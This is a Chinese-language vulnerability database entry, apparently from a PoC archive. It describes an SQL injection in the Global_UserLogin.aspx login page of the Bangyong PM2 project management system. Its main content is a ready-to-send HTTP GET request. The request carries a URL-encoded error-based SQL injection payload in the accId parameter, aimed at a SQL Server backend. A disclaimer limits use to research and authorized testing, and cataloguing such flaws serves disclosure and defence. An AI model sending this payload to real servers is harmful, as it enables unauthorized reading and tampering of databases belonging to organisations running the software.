---
title: 邦永PM2项目管理系统 Global_UserLogin.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 邦永PM2项目管理系统
published: '2024-06-03'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/df9a988e-df3c-41a3-a3d1-fcaaf2b9db27
biupoc_url: https://poc.biu.life/ti/TZr1deBXUHHdJTKLLju8gjbq9M_Nii5C_rzKtRGierOi9B_YgX2QxpoLzybFgYcd2Ttsse42QrGMayXx3LYFv2cdAj7-wxAuPyG7h9yEcMxPQ_nn7w5fGGjwzss
references:
- https://stack.chaitin.com/vuldb/detail/df9a988e-df3c-41a3-a3d1-fcaaf2b9db27
---

# 邦永PM2项目管理系统 Global_UserLogin.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TZr1deBXUHHdJTKLLju8gjbq9M_Nii5C_rzKtRGierOi9B_YgX2QxpoLzybFgYcd2Ttsse42QrGMayXx3LYFv2cdAj7-wxAuPyG7h9yEcMxPQ_nn7w5fGGjwzss) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：邦永PM2项目管理系统
- **收录日期**：2024-06-03
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /Global/Global_UserLogin.aspx?accId=1%27%2B%28SELECT%20CHAR%2888%29%2BCHAR%28110%29%2BCHAR%28115%29%2BCHAR%2880%29%20WHERE%202116%3D2116%20AND%201824%20IN%20%28SELECT%20%28CHAR%28113%29%2BCHAR%28107%29%2BCHAR%28122%29%2BCHAR%28118%29%2BCHAR%28113%29%2B%28SELECT%20%28CASE%20WHEN%20%28SYSDATETIME%28%29%3DSYSDATETIME%28%29%29%20THEN%20CHAR%2849%29%20ELSE%20CHAR%2848%29%20END%29%29%2BCHAR%28113%29%2BCHAR%2898%29%2BCHAR%28112%29%2BCHAR%28120%29%2BCHAR%28113%29%29%29%29%2B%27&loginCode=&password=&type= HTTP/1.1
```

独立文件：[`pocs/2024/2024_邦永pm2项目管理系统-global-userlogin-aspx-sql注入漏洞.http`](../../pocs/2024/2024_邦永pm2项目管理系统-global-userlogin-aspx-sql注入漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/df9a988e-df3c-41a3-a3d1-fcaaf2b9db27
